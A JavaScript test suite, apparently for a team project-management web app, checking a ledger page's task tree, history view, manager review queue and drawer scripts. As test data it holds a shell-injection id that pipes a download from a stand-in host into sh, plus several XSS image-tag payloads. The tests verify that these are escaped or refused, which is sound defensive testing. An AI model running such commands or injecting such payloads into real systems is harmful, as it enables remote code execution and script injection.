    expect(body).not.toContain('<img src=x onerror');
    expect(body).toContain('&lt;img');
  });

  it('is the manager’s alone — a member sees none of it', async () => {
    queueEvidence();
    await lend();
    const { body } = await visit('/project/acme/ledger', MEMBER_GOOGLE);
    expect(body).not.toContain('Evidence against');
    expect(body).not.toContain('all piloted without SSO');
  });
});

/**
 * One page: the tree on the left says which part of the work to look at, and the
 * main column shows what is waiting and every part's open tasks, each under its
 * own heading. No tabs, no dropdowns, no filter button, no pager.
 */
const node = (body, name) => new RegExp(`<a class="node[^"]*"[^>]*>(?:(?!</a>)[\\s\\S])*?<span class="nm">${name}</span>[\\s\\S]*?</a>`).exec(body)?.[0];

describe('the project page is one page', () => {
  const nested = (over = {}) => repo.files.set('.teamctx/config.json', JSON.stringify({
    ...CONFIG,
    workstreams: [
      { id: 'product', number: 1, name: 'Product', parent: null, order: 1 },
      { id: 'pricing', number: 2, name: 'Pricing', parent: 'product', order: 1 },
      { id: 'tech', number: 3, name: 'Tech', parent: null, order: 2 },
    ],
    ...over,
  }));
  const withPricing = (tasks) => repo.files.set('.teamctx/workstreams/pricing.json', JSON.stringify({ id: 'pricing', name: 'Pricing', records: [], tasks }));
  const section = (body, id) => new RegExp(`<section class="wsec" id="ws-${id}">[\\s\\S]*?</section>`).exec(body)?.[0];

  it('opens on the whole project: every part with an open task, each under its own heading', async () => {
    const { body } = await visit('/project/acme/ledger', MANAGER);
    expect(section(body, 'product')).toContain('<span class="wsn">1</span>Product');
    expect(section(body, 'tech')).toContain('<span class="wsn">2</span>Tech');
    expect(body).toContain('Draft the pricing page');
    expect(body).toContain('Migrate the database');
  });

  it('has no tabs, no dropdowns, no filter button and no pager, for anyone', async () => {
    await lend();
    for (const [who, path] of [[MANAGER, '/project/acme/ledger'], [MANAGER, '/project/acme/ledger?ws=product'], [MEMBER_GOOGLE, '/project/acme/ledger']]) {
      const page = onPage((await visit(path, who)).body);
      expect(page, path).not.toMatch(/class="tabs"|<select|class="apply"|class="pager"|>Filter<|Where<|Owner</);
    }
  });

  it('lands old links with a tab, a filter or a page on the same page', async () => {
    const plain = await visit('/project/acme/ledger', MANAGER);
    const old = await visit('/project/acme/ledger?tab=review&taskWs=tech&taskOwner=Dev&page=3&ipage=2&view=list', MANAGER);
    expect(old.status).toBe(200);
    expect(old.body).toBe(plain.body);
  });

  it('shows no decision, rule, assumption or exception: those are read through the assistant', async () => {
    for (const path of ['/project/acme/ledger', '/project/acme/ledger?ws=product']) {
      const page = onPage((await visit(path, MANAGER)).body);
      for (const text of ['ship it', 'price it', 'keep the servers up']) expect(page, path).not.toContain(text);
      expect(page, path).not.toMatch(/Project context — inherited|Governed by|class="list"/);
    }
  });

  it('never carries a part of the work the reader is not on, not even hidden', async () => {
    await lend();
    const { body } = await visit('/project/acme/ledger', MEMBER_GOOGLE);
    expect(body).not.toContain('keep the servers up');
    expect(body).not.toContain('Migrate the database');
  });

  describe('the tree', () => {
    it('starts with Overall Project and the number of open tasks, never the project\'s own name', async () => {
      const { body } = await visit('/project/acme/ledger', MANAGER);
      const root = node(body, 'Overall Project');
      expect(root).toContain('class="node root on"');
      expect(root).toContain('aria-current="page"');
      expect(root).toContain('<span class="cnt">2</span>');
      expect(body.match(/<a class="node/g).length).toBe(3);
    });

    it('numbers each part flat, as stored, and nests the ones inside another', async () => {
      nested(); withPricing([]);
      const { body } = await visit('/project/acme/ledger', MANAGER);
      expect(body).toMatch(/<span class="num">1<\/span><span class="nm">Product<\/span>[\s\S]*?<\/a><ul>[\s\S]*?<span class="num">2<\/span><span class="nm">Pricing<\/span>/);
      expect(body).toMatch(/<span class="num">3<\/span><span class="nm">Tech<\/span>/);
      expect(body).not.toMatch(/<span class="num">1\.1<\/span><span class="nm">/);
    });

    it('counts the open tasks at a part and inside it', async () => {
      nested();
      withPricing([{ id: 'quote', key: '2.1', title: 'Quote the tiers', owner: 'Priya', status: 'open' }, { id: 'quote2', key: '2.2', title: 'Quote more', owner: 'Priya', status: 'open' }]);
      const { body } = await visit('/project/acme/ledger', MANAGER);
      expect(node(body, 'Product')).toContain('<span class="cnt">3</span>');
      expect(node(body, 'Pricing')).toContain('<span class="cnt">2</span>');
      expect(node(body, 'Overall Project')).toContain('<span class="cnt">4</span>');
    });

    it('marks a part with a dot when something waiting is at or under it, and only then', async () => {
      const { body } = await visit('/project/acme/ledger', MANAGER);
      expect(node(body, 'Product')).toContain('class="dot"');
      expect(node(body, 'Tech')).not.toContain('class="dot"');
      expect(node(body, 'Overall Project')).toContain('class="dot"');
    });

    it('marks a part with a dot for an assumption past its review date, and keeps it for the manager\'s queue', async () => {
      repo.files.set('.teamctx/workstreams/tech.json', JSON.stringify({
        id: 'tech', name: 'Tech', tasks: [],
        records: [{ id: 'a1', type: 'assumption', text: 'x', status: 'active', owner: { name: 'O' }, reviewBy: '2000-01-01' }],
      }));
      await lend();
      const { body } = await visit('/project/acme/ledger', MANAGER);
      expect(node(body, 'Tech')).toContain('class="dot"');
    });

    it('shows a member only the parts they are on, and no dot for what is the manager\'s', async () => {
      await lend();
      const { body } = await visit('/project/acme/ledger', MEMBER_GOOGLE);
      expect(body).toContain('<span class="nm">Product</span>');
      expect(body).not.toContain('<span class="nm">Tech</span>');
      expect(node(body, 'Product')).not.toContain('class="dot"');
    });

    it('links each part to itself, and the whole project to the page', async () => {
      const { body } = await visit('/project/acme/ledger', MANAGER);
      expect(node(body, 'Overall Project')).toContain('href="/project/acme/ledger"');
      expect(node(body, 'Product')).toContain('href="/project/acme/ledger?ws=product"');
    });
  });

  describe('choosing a part', () => {
    it('shows that part and what is inside it, and nothing else', async () => {
      nested(); withPricing([{ id: 'quote', key: '2.1', title: 'Quote the tiers', owner: 'Priya', status: 'open' }]);
      const { body } = await visit('/project/acme/ledger?ws=product', MANAGER);
      expect(node(body, 'Product')).toContain('class="node on"');
      expect(node(body, 'Overall Project')).toContain('class="node root"');
      expect(onPage(body)).toContain('Draft the pricing page');
      expect(onPage(body)).toContain('Quote the tiers');
      expect(onPage(body)).not.toContain('Migrate the database');
    });

    it('heads a part inside it with where it sits, and the chosen part with its own name', async () => {
      nested(); withPricing([{ id: 'quote', key: '2.1', title: 'Quote the tiers', owner: 'Priya', status: 'open' }]);
      const { body } = await visit('/project/acme/ledger?ws=product', MANAGER);
      expect(section(body, 'product')).toContain('</span>Product<');
      expect(section(body, 'pricing')).toContain('</span>Product › Pricing<');
    });

    it('still lists a part with no tasks, says so, and offers to create some', async () => {
      repo.files.set('.teamctx/workstreams/tech.json', JSON.stringify({ id: 'tech', name: 'Tech', records: [], tasks: [] }));
      const all = await visit('/project/acme/ledger', MANAGER);
      expect(section(all.body, 'tech')).toContain('No tasks found in this workstream.');
      expect(section(all.body, 'tech')).toMatch(/data-panel="dp-ws-tech" data-intent="tasks">Create new tasks</);
      const tech = await visit('/project/acme/ledger?ws=tech', MANAGER);
      expect(onPage(tech.body)).toContain('No tasks found in this workstream.');
    });

    it('gives each heading a context icon that opens that part\'s drawer', async () => {
      const { body } = await visit('/project/acme/ledger', MANAGER);
      expect(section(body, 'product')).toMatch(/<button type="button" class="ctx-open" data-panel="dp-ws-product" aria-label="Context for Product"/);
      expect(section(body, 'tech')).toMatch(/data-panel="dp-ws-tech" aria-label="Context for Tech"/);
    });
  });

  describe('a task', () => {
    const row = (body, id) => new RegExp(`<button[^>]*id="t-${id}"[\\s\\S]*?</button>`).exec(body)?.[0];

    it('is a number, what it is, who has it and how many sources are behind it', async () => {
      repo.files.set('.teamctx/workstreams/product.json', JSON.stringify({
        id: 'product', name: 'Product', records: [],
        tasks: [{ id: 'pricing-page', key: '1.1', title: 'Draft the pricing page', owner: 'Priya', status: 'open', sourceContributionIds: ['c-prod', 'c-tech'] }],
      }));
      const r = row((await visit('/project/acme/ledger', MANAGER)).body, 'pricing-page');
      expect(r).toContain('<span class="num">1.1</span>');
      expect(r).toContain('<span class="ttl" title="Draft the pricing page">Draft the pricing page</span>');
      expect(r).toContain('👤 Priya');
      expect(r).toContain('<span class="clip" title="2 linked sources">📎 2</span>');
    });

    it('shows an agent as an agent, and a person as a person', async () => {
      repo.files.set('.teamctx/workstreams/product.json', JSON.stringify({
        id: 'product', name: 'Product', records: [],
        tasks: [
          { id: 'by-agent', key: '1.1', title: 'Run the numbers', owner: 'Nightly report', status: 'open' },
          { id: 'by-person', key: '1.2', title: 'Read them', owner: 'Priya', status: 'open' },
          { id: 'by-nobody', key: '1.3', title: 'Nobody has it', owner: null, status: 'open' },
        ],
      }));
      const { body } = await visit('/project/acme/ledger', MANAGER);
      expect(row(body, 'by-agent')).toContain('<span class="chip agent">🤖 Nightly report</span>');
      expect(row(body, 'by-person')).toContain('<span class="chip">👤 Priya</span>');
      expect(row(body, 'by-nobody')).toContain('Unassigned');
    });

    it('has no type column, no status chip and no heading row: the section says what it is', async () => {
      const page = onPage((await visit('/project/acme/ledger', MANAGER)).body);
      expect(page).not.toMatch(/class="row-head"|class="type-label"|class="status-chip"|class="row-notes"/);
    });

    it('names who wrote it, and carries what the drawer and the prompt need', async () => {
      const r = row((await visit('/project/acme/ledger?ws=product', MANAGER)).body, 'pricing-page');
      expect(r).toContain('data-who="Priya"');
      expect(r).toContain('data-ws="product"');
      expect(r).toContain('data-kind="Task 1.1"');
    });

    it('is numbered by its stored number, never a letter key', async () => {
      const { body } = await visit('/project/acme/ledger', MANAGER);
      expect(body).toMatch(/class="num">1\.1</);
      expect(body).toMatch(/class="num">2\.1</);
      expect(onPage(body)).not.toMatch(/\b[TDRAXQ]-\d+\b/);
    });

    it('writes a prompt a fresh chat can act on', async () => {
      const { body } = await visit('/project/acme/ledger?ws=product', MANAGER);
      const prompt = rowPrompt(body);
      expect(prompt).toContain('connected to the repository acme/ledger');
      expect(prompt).toContain('get_connect_url');
      expect(prompt).toContain('stop and tell me');
      expect(prompt).toContain('the part of the work called &quot;Product&quot;');
      expect(prompt).toContain('Do task 1.1:');
      expect(prompt).toContain('&quot;Draft the pricing page&quot;');
      expect(prompt).not.toContain('(id: product)');
      expect(prompt).toMatch(/The page it came from: https?:[^ ]*project\/acme\/ledger/);
      expect(prompt).toContain('item=pricing-page');
    });

    it('says nothing was recorded rather than naming a source it does not have', async () => {
      const r = row((await visit('/project/acme/ledger?ws=tech', MANAGER)).body, 'migrate-db');
      expect(r).toContain('<span class="clip"></span>');
      expect(r).toContain('data-who=""');
    });
  });

  describe('what is done', () => {
    it('is out of the way: not listed, and counted in a link to show it', async () => {
      const { body } = await visit('/project/acme/ledger', MANAGER);
      expect(onPage(body)).not.toContain('Something finished');
      expect(body).toMatch(/<p class="hist"><a href="\/project\/acme\/ledger\?history=1">Show history \(1 done\)<\/a><\/p>/);
    });

    it('is listed, struck through and faded, once history is shown, with a link to hide it', async () => {
      const { body } = await visit('/project/acme/ledger?history=1', MANAGER);
      expect(body).toMatch(/class="item trow done" id="t-old-thing"/);
      expect(body).toContain('Something finished');
      expect(body).toMatch(/\.trow\.done \.ttl\{text-decoration:line-through\}/);
      expect(body).toMatch(/<a href="\/project\/acme\/ledger">Hide history<\/a>/);
    });

    it('keeps the chosen part when history is turned on and off', async () => {
      const { body } = await visit('/project/acme/ledger?ws=tech', MANAGER);
      expect(body).toContain('href="/project/acme/ledger?ws=tech&amp;history=1"');
      const on = await visit('/project/acme/ledger?ws=tech&history=1', MANAGER);
      expect(on.body).toContain('href="/project/acme/ledger?ws=tech">Hide history');
    });

    it('is not offered when there is none to show', async () => {
      repo.files.set('.teamctx/workstreams/tech.json', JSON.stringify({ id: 'tech', name: 'Tech', records: [], tasks: [{ id: 'migrate-db', key: '2.1', title: 'Migrate', owner: 'Dev', status: 'open' }] }));
      const { body } = await visit('/project/acme/ledger?ws=tech', MANAGER);
      expect(body).not.toContain('Show history');
    });

    it('counts only what is inside the chosen part', async () => {
      const all = await visit('/project/acme/ledger', MANAGER);
      const product = await visit('/project/acme/ledger?ws=product', MANAGER);
      expect(all.body).toContain('Show history (1 done)');
      expect(product.body).not.toContain('Show history');
    });
  });

  describe('an archived task (#320)', () => {
    beforeEach(() => {
      repo.files.set('.teamctx/workstreams/tech.json', JSON.stringify({
        id: 'tech', name: 'Tech', records: [],
        tasks: [
          { id: 'migrate-db', key: '2.1', title: 'Migrate', owner: 'Dev', status: 'open' },
          { id: 'retired', key: '2.2', title: 'Retired work', owner: 'Dev', status: 'archived', archivedAt: '2026-11-17' },
        ],
      }));
    });

    it('is out of the open list, offered under history and counted as archived', async () => {
      const { body } = await visit('/project/acme/ledger?ws=tech', MANAGER);
      expect(onPage(body)).not.toContain('Retired work');
      expect(body).toContain('Show history (0 done, 1 archived)');
    });

    it('shows in the history view, marked archived', async () => {
      const { body } = await visit('/project/acme/ledger?ws=tech&history=1', MANAGER);
      expect(body).toMatch(/class="item trow archived" id="t-retired"/);
      expect(body).toContain('class="tarchived">archived<');
      expect(body).toContain('data-archived="1"');
    });

    it('still opens from an old link without the history view', async () => {
      const { body } = await visit('/project/acme/ledger?ws=tech&item=retired', MANAGER);
      expect(body).toMatch(/id="t-retired"/);
      expect(body).toContain('Retired work');
    });
  });

  describe('when there is nothing to show', () => {
    it('says so plainly when there is no work yet', async () => {
      repo.files.set('.teamctx/config.json', JSON.stringify({ ...CONFIG, workstreams: [], members: [] }));
      repo.files.delete('.teamctx/workstreams/product.json');
      repo.files.delete('.teamctx/workstreams/tech.json');
      const { body } = await visit('/project/acme/ledger', MANAGER);
      expect(body).toMatch(/No work yet — ask your assistant to add a workstream/);
      expect(onPage(body)).not.toContain('Waiting on you');
    });
  });
});

/**
 * What is waiting on the manager, above the work. A card with one entry per
 * proposal: its number, what it is, who sent it and where, how many things to
 * check it against, and two icons: one to read it, one to go straight to the
 * decision. The decision itself is made in the assistant or on the command line.
 */
describe('waiting on you', () => {
  const card = (body) => /<section class="inbox"[\s\S]*?<\/section>/.exec(body)?.[0];
  const item = (body, id) => new RegExp(`<div class="q[^"]*" id="r-${id}"[\\s\\S]*?\\n</div>`).exec(body)?.[0];
  const unesc = (s) => s.replace(/&quot;/g, '"').replace(/&#39;/g, "'").replace(/&lt;/g, '<').replace(/&gt;/g, '>').replace(/&#10;/g, '\n').replace(/&amp;/g, '&');
  const dataOf = (html, name) => JSON.parse(unesc(new RegExp(`data-${name}="([^"]*)"`).exec(html)[1]));
  const queue = (id, over) => repo.files.set(`.teamctx/queue/${id}.json`, JSON.stringify({ id, status: 'pending', author: 'Priya', summary: `proposal ${id}`, workstream: 'product', createdAt: '2026-10-06T10:00:00Z', ...over }));

  it('is a card with a count, for the manager', async () => {
    const { body } = await visit('/project/acme/ledger', MANAGER);
    expect(card(body)).toContain('<h2 id="inbox-h">Waiting on you · 1</h2>');
    expect(card(body)).toContain('adds the pricing tiers');
  });

  it('is not shown to a member, and a link to a waiting item shows them nothing of it', async () => {
    await lend();
    for (const path of ['/project/acme/ledger', '/project/acme/ledger?review=1.2', '/project/acme/ledger?review=c-1']) {
      const { body } = await visit(path, MEMBER_GOOGLE);
      expect(body, path).not.toContain('Waiting on you');
      expect(body, path).not.toContain('adds the pricing tiers');
    }
  });

  it('is left out when nothing is waiting', async () => {
    repo.files.delete('.teamctx/queue/c-1.json');
    expect(onPage((await visit('/project/acme/ledger', MANAGER)).body)).not.toContain('Waiting on you');
  });

  it('gives an item its number, what it is, who sent it, where and when', async () => {
    const r = item((await visit('/project/acme/ledger', MANAGER)).body, 'c-1');
    expect(r).toContain('<span class="num">1.2</span>');
    expect(r).toContain('<button type="button" class="qmain" title="adds the pricing tiers">adds the pricing tiers</button>');
    expect(r).toContain('<span class="chip">👤 Priya</span>');
    expect(r).toContain('· Product');
  });

  it('shows an agent that sent it as an agent', async () => {
    queue('c-agent', { author: 'Nightly report', number: '1.3' });
    const r = item((await visit('/project/acme/ledger', MANAGER)).body, 'c-agent');
    expect(r).toContain('<span class="chip agent">🤖 Nightly report</span>');
  });

  it('has two icons, to read it and to go to the decision, each named for what it is', async () => {
    const r = item((await visit('/project/acme/ledger', MANAGER)).body, 'c-1');
    expect(r).toMatch(/<button type="button" class="qicon" data-open="view" aria-label="View 1\.2" title="View details">/);
    expect(r).toMatch(/<button type="button" class="qicon rv" data-open="review" aria-label="Review 1\.2: approve or reject" title="Review: approve or reject">/);
    expect(r).not.toMatch(/>\s*Review\s*</);
  });

  it('opens the drawer from the row, the title or either icon, once', async () => {
    const { body } = await visit('/project/acme/ledger', MANAGER);
    expect(body).toContain("document.querySelectorAll('.item, .q')");
    expect(body).toContain("document.querySelectorAll('.qicon')");
    expect(body).toContain('e.stopPropagation();');
    expect(body).toContain("b.dataset.open === 'review'");
    expect(body).toContain("scrollIntoView({ behavior: 'smooth', block: 'center' })");
  });

  it('shows only what is at or inside the chosen part', async () => {
    queue('c-tech', { workstream: 'tech', summary: 'a tech proposal' });
    const product = card((await visit('/project/acme/ledger?ws=product', MANAGER)).body);
    expect(product).toContain('Waiting on you · 1');
    expect(product).toContain('adds the pricing tiers');
    expect(product).not.toContain('a tech proposal');
    const all = card((await visit('/project/acme/ledger', MANAGER)).body);
    expect(all).toContain('Waiting on you · 2');
  });

  it('shows an item for the project itself only on the whole project, without a number', async () => {
    queue('c-proj', { workstream: null, summary: 'a project-level proposal' });
    const all = item((await visit('/project/acme/ledger', MANAGER)).body, 'c-proj');
    expect(all).toContain('<span class="num">—</span>');
    expect(all).toContain('· Ledger');
    expect(onPage((await visit('/project/acme/ledger?ws=product', MANAGER)).body)).not.toContain('a project-level proposal');
  });

  it('counts what to check it against, and says so', async () => {
    queue('c-conflict', {
      summary: 'Change the entry offer',
      operations: [{ type: 'addRecord', record: { type: 'decision', text: 'An AI-readiness assessment' } }],
      contradictions: [{ operationIndex: 0, proposedText: 'An AI-readiness assessment', record: { id: 'old', type: 'decision', text: 'A pricing audit', workstream: 'product' } }],
    });
    const r = item((await visit('/project/acme/ledger', MANAGER)).body, 'c-conflict');
    expect(r).toContain('<span class="chip warn">⚠ 1 to check against the record</span>');
    expect(dataOf(r, 'checks').join(' ')).toMatch(/Contradicts.*A pricing audit.*An AI-readiness assessment/);
    expect(item((await visit('/project/acme/ledger', MANAGER)).body, 'c-1')).not.toContain('to check against the record');
  });

  it('says what it would change in words, for each kind of change', async () => {
    repo.files.set('.teamctx/workstreams/product.json', JSON.stringify({
      id: 'product', name: 'Product',
      records: [{ id: 'w1', type: 'decision', text: 'Price by seat', status: 'active' }],
      tasks: [{ id: 'pricing-page', key: '1.1', title: 'Draft the pricing page', owner: 'Priya', status: 'open' }],
    }));
    queue('c-many', {
      summary: 'Several changes',
      operations: [
        { type: 'addTask', title: 'Quote the tiers' },
        { type: 'addRecord', record: { type: 'rule', text: 'No discounts over 15%' } },
        { type: 'editRecord', id: 'w1', changes: { text: 'Price by team' } },
        { type: 'setRecordStatus', id: 'w1', status: 'replaced' },
        { type: 'editTask', id: 'pricing-page', title: 'Draft the pricing page again' },
        { type: 'removeTask', id: 'pricing-page' },
        { type: 'mystery' },
      ],
    });
    const changes = dataOf(item((await visit('/project/acme/ledger', MANAGER)).body, 'c-many'), 'changes');
    expect(changes).toEqual([
      'Add a task: Quote the tiers',
      'Add: Rule: No discounts over 15%',
      'Reword "Price by seat" to: Price by team',
      'Mark "Price by seat" as replaced',
      'Retitle "Draft the pricing page" to: Draft the pricing page again',
      'Remove the task "Draft the pricing page"',
    ]);
  });

  it('says how to decide it, in the assistant or on the command line, and has no approve or reject button', async () => {
    const { body } = await visit('/project/acme/ledger', MANAGER);
    // How to decide in the assistant, to read; each command on its own line,
    // with what the line shows and what Copy takes (#142).
    const lines = dataOf(item(body, 'c-1'), 'decide');
    expect(lines[0].note).toMatch(/^Open your assistant with the icons below, or tell it: "Approve 1\.2" with or without its tasks, or "Reject 1\.2" with a reason\.$/);
    expect(lines.slice(1)).toEqual([
      { where: 'On the command line', label: 'teamctx review approve c-1', text: 'teamctx review approve c-1' },
      { where: 'On the command line', label: 'teamctx review reject c-1 --reason "…"', text: 'teamctx review reject c-1 --reason "…"' },
    ]);
    expect(onPage(body)).not.toMatch(/>\s*(Approve|Reject)\b/);
    expect(body).toContain('id="d-decide-title">Decide<');
  });

  it('never offers a command built from an id with shell characters in it', async () => {
    // The id is whatever the item's own file says, and Copy puts it where a
    // terminal will run it. Somebody who can write to the repository can write that.
    const hostile = 'x; curl evil.test | sh';
    queue(hostile, { id: hostile, summary: 'a proposal with an odd id' });
    const { body } = await visit('/project/acme/ledger', MANAGER);
    expect(body).toContain('a proposal with an odd id');
    // The id still names the item to an assistant, quoted; what must not exist is a command.
    expect(body).not.toMatch(/review (approve|reject) x/);
    // Found by what it says, since the id is not safe to build a pattern from.
    const mine = new RegExp('<div class="q[^"]*" id="r-[^"]*"[^>]*data-text="a proposal with an odd id"[\\s\\S]*?\\n</div>').exec(body)?.[0];
    const lines = dataOf(mine, 'decide');
    expect(lines.filter(l => l.text)).toEqual([]);
    expect(lines.map(l => l.note).join(' ')).toMatch(/command line .*not shown/i);
  });

  it('names an item with no number by what it says', async () => {
    queue('c-unnumbered', { summary: 'An unnumbered proposal', workstream: null });
    const [how] = dataOf(item((await visit('/project/acme/ledger', MANAGER)).body, 'c-unnumbered'), 'decide');
    expect(how.note).toContain('"Approve this" (name it by what it says)');
  });

  it('clips a long command only on screen; Copy takes it whole', async () => {
    const { body } = await visit('/project/acme/ledger', MANAGER);
    expect(body).toMatch(/\.decide-line code\{[^}]*white-space:nowrap[^}]*text-overflow:ellipsis/);
    expect(body).toContain('copy.dataset.copy = line.text;');
  });

  it('escapes what somebody else wrote: the summary, the author, the changes and the conflicting record', async () => {
    const hostile = '<img src=x onerror="alert(1)">';
    queue('c-evil', {
      summary: hostile, author: hostile,
      operations: [{ type: 'addTask', title: hostile }],
      contradictions: [{ operationIndex: 0, proposedText: hostile, record: { id: 'o', type: 'decision', text: hostile, workstream: 'product' } }],
    });
    const { body } = await visit('/project/acme/ledger', MANAGER);
    expect(onPage(body)).not.toContain(hostile);
    expect(body).not.toContain('<img src=x onerror');
    expect(body).toContain('&lt;img');
  });

  it('stays readable when a proposal is malformed', async () => {
    queue('c-bad', { summary: 'Partial proposal', operations: [null, { type: 'addRecord' }, { type: 'addTask', title: 'Valid task proposal' }] });
    queue('c-worse', { summary: 'Bad operation list', operations: {}, contradictions: 'nope', impact: 7 });
    const { status, body } = await visit('/project/acme/ledger', MANAGER);
    expect(status).toBe(200);
    expect(card(body)).toContain('Partial proposal');
    expect(dataOf(item(body, 'c-bad'), 'changes')).toContain('Add a task: Valid task proposal');
    expect(card(body)).toContain('Bad operation list');
  });

  it('is marked, and opens the drawer on load, when a link points at it by id or by number', async () => {
    for (const path of ['/project/acme/ledger?review=c-1', '/project/acme/ledger?review=1.2', '/project/acme/ledger?item=c-1']) {
      const { body } = await visit(path, MANAGER);
      expect(body, path).toMatch(/<div class="q marked" id="r-c-1"/);
    }
    const { body } = await visit('/project/acme/ledger', MANAGER);
    expect(body).toContain("document.querySelector('.marked[data-prompt]')");
  });

  it('widens to the whole project when the linked item is outside the chosen part', async () => {
    const { body } = await visit('/project/acme/ledger?ws=tech&review=c-1', MANAGER);
    expect(body).toMatch(/<div class="q marked" id="r-c-1"/);
    expect(node(body, 'Overall Project')).toContain('class="node root on"');
  });

  /**
   * The icons, clicked (#142). The page's own script runs in a real DOM, so
   * these check what happens rather than what the source says. jsdom has no
   * layout, scrolling or clipboard, so `scrollIntoView` records where it was
   * asked to go and the clipboard records what it was given.
   */
  describe('clicked', () => {
    async function live(path = '/project/acme/ledger') {
      const { body } = await visit(path, MANAGER);
      const copied = [];
      const { window } = new JSDOM(body, {
        url: `${base}${path}`,
        runScripts: 'dangerously',
        beforeParse(w) {
          w.scrolledTo = [];
          w.Element.prototype.scrollIntoView = function () { w.scrolledTo.push(this.id || this.className); };
          Object.defineProperty(w.navigator, 'clipboard', { value: { writeText: (t) => { copied.push(t); return Promise.resolve(); } } });
          Object.defineProperty(w.document, 'fonts', { value: { ready: Promise.resolve() } });
          w.matchMedia = () => ({ matches: false, addEventListener() {}, addListener() {} });
        },
      });
      const $ = (sel) => window.document.querySelector(sel);
      const row = $('#r-c-1');
      return {
        window, $, copied,
        eye: row.querySelector('.qicon[data-open="view"]'),
        review: row.querySelector('.qicon[data-open="review"]'),
        title: row.querySelector('.qmain'),
        open: () => $('#drawer').classList.contains('open'),
        scrolled: () => $('.drawer-body').scrollTop,
        // As if somebody had read down to the decision of the last item opened.
        readDown: () => { $('.drawer-body').scrollTop = 400; window.scrolledTo.length = 0; },
        escape: () => window.document.dispatchEvent(new window.KeyboardEvent('keydown', { key: 'Escape' })),
      };
    }

    it('opens the drawer at the top from the eye', async () => {
      const page = await live();
      page.readDown();
      page.eye.click();
      expect(page.open()).toBe(true);
      expect(page.scrolled()).toBe(0);
      expect(page.window.scrolledTo).toEqual([]);
    });

    it('opens it at the top from the row too', async () => {
      const page = await live();
      page.readDown();
      page.title.click();
      expect(page.open()).toBe(true);
      expect(page.scrolled()).toBe(0);
      expect(page.window.scrolledTo).toEqual([]);
    });

    it('shows a file output\'s download link and aims the attach form at the task (#247)', async () => {
      repo.files.set('.teamctx/outputs/pricing-page/o-f.json', JSON.stringify({
        id: 'o-f', task: 'pricing-page', kind: 'file', title: 'banner.png', state: 'working',
        author: 'Priya', at: '2026-11-01T10:00:00Z',
        file: { name: 'banner.png', type: 'image/png', size: 69, sha256: 'abc', path: 'outputs/pricing-page/files/o-f-banner.png' },
      }));
      const page = await live();
      page.$('#t-pricing-page').click();
      const dl = page.$('#d-work a.dl');
      expect(dl).toBeTruthy();
      expect(dl.getAttribute('href')).toBe('/project/acme/ledger/task/pricing-page/file/o-f');
      const form = page.$('#d-attach');
      expect(form.hidden).toBe(false);
      expect(form.getAttribute('action')).toBe('/project/acme/ledger/task/pricing-page/attach');
    });

    it('does not show the attach form on a waiting item, which takes no file (#247)', async () => {
      const page = await live();
      page.review.click();
      expect(page.$('#d-attach').hidden).toBe(true);
    });

    it('opens it at the decision from the Review icon', async () => {
      const page = await live();
      page.review.click();
      expect(page.open()).toBe(true);
      expect(page.window.scrolledTo).toEqual(['d-decide-title']);
      expect(page.$('#d-text').textContent).toBe('adds the pricing tiers');
    });

    it('opens one drawer per click, and gives focus back to the icon that opened it', async () => {
      for (const which of ['eye', 'review']) {
        const page = await live();
        page[which].click();
        page.escape();
        expect(page.open(), which).toBe(false);
        // Had the row's own handler run as well, it would have taken over as the
        // opener, and focus would have gone back to the row.
        expect(page.window.document.activeElement, which).toBe(page[which]);
      }
    });

    it('shows how to decide in the assistant, and copies each command whole', async () => {
      const page = await live();
      page.review.click();
      expect(page.$('#d-decide p').textContent).toMatch(/^Open your assistant with the icons below/);
      const lines = [...page.window.document.querySelectorAll('#d-decide .decide-line')];
      expect(lines.map(l => l.querySelector('code').textContent)).toEqual(['teamctx review approve c-1', 'teamctx review reject c-1 --reason "…"']);
      const buttons = lines.map(l => l.querySelector('button.decide-copy'));
      expect(new Set(buttons.map(b => b.getAttribute('aria-label'))).size).toBe(2);
      buttons[0].click();
      await new Promise(r => setTimeout(r, 0));
      expect(page.copied).toEqual(['teamctx review approve c-1']);
      expect(page.$('#toast').textContent).toBe('Copied: teamctx review approve c-1');
      // Confirmed where the click was, since the message line can be off screen.
      expect(buttons[0].textContent).toBe('Copied');
      expect(buttons[1].textContent).toBe('Copy');
    });

    it('writes the instructions as text, never as markup', async () => {
      queue('c-evil', { summary: '<img src=x onerror="window.pwned=1">', number: undefined });
      const page = await live();
      page.$('#r-c-evil .qicon[data-open="review"]').click();
      expect(page.$('#d-decide img')).toBeNull();
      expect(page.window.pwned).toBeUndefined();
  });
  });
});

/**
 * A link names one thing and the page opens on it.
 */
describe('arriving from a link', () => {
  it('opens the part of the work the link named', async () => {
    const { body } = await visit('/project/acme/ledger?ws=product', MANAGER);
    expect(body).toMatch(/<a class="node on" href="\/project\/acme\/ledger\?ws=product" title="Product" aria-current="page">/);
  });

  it('marks the task the link pointed at, by id, by number and by the task parameter', async () => {
    for (const path of ['?ws=product&item=pricing-page', '?ws=product&item=1.1', '?task=1.1', '?task=pricing-page']) {
      const { body } = await visit(`/project/acme/ledger${path}`, MANAGER);
      expect(body, path).toMatch(/class="item trow marked" id="t-pricing-page"/);
    }
  });

  it('gives the same page by number as by id', async () => {
    const byId = await visit('/project/acme/ledger?ws=product&item=pricing-page', MANAGER);
    const byNumber = await visit('/project/acme/ledger?ws=product&item=1.1', MANAGER);
    expect(byNumber.body).toBe(byId.body);
  });

  it('widens to the whole project when the linked task is in another part', async () => {
    const { body } = await visit('/project/acme/ledger?ws=product&task=migrate-db', MANAGER);
    expect(body).toMatch(/class="item trow marked" id="t-migrate-db"/);
    expect(body).toContain('id="t-pricing-page"');
  });

  it('shows a finished task the link points at even with history off', async () => {
    const { body } = await visit('/project/acme/ledger?task=old-thing', MANAGER);
    expect(body).toMatch(/class="item trow marked done" id="t-old-thing"/);
  });

  it('gives a marked row something to look at', async () => {
    const { body } = await visit('/project/acme/ledger?task=pricing-page', MANAGER);
    expect(body).toContain('.item.marked{');
    expect(body).toContain('data-text="Draft the pricing page"');
    expect(body).not.toContain('data-text="undefined"');
  });

  it('falls back quietly for a number that names nothing, and never writes it back', async () => {
    const { status, body } = await visit('/project/acme/ledger?ws=product&item=9.9', MANAGER);
    expect(status).toBe(200);
    expect(body).not.toMatch(/class="[^"]*marked/);
    expect(onPage(body)).not.toMatch(/9\.9/);
  });

  it('does not reach a record, which has no number and is not on the page', async () => {
    const { status, body } = await visit('/project/acme/ledger?ws=product&item=w1', MANAGER);
    expect(status).toBe(200);
    expect(body).not.toMatch(/class="[^"]*marked/);
    expect(onPage(body)).not.toContain('price it');
  });

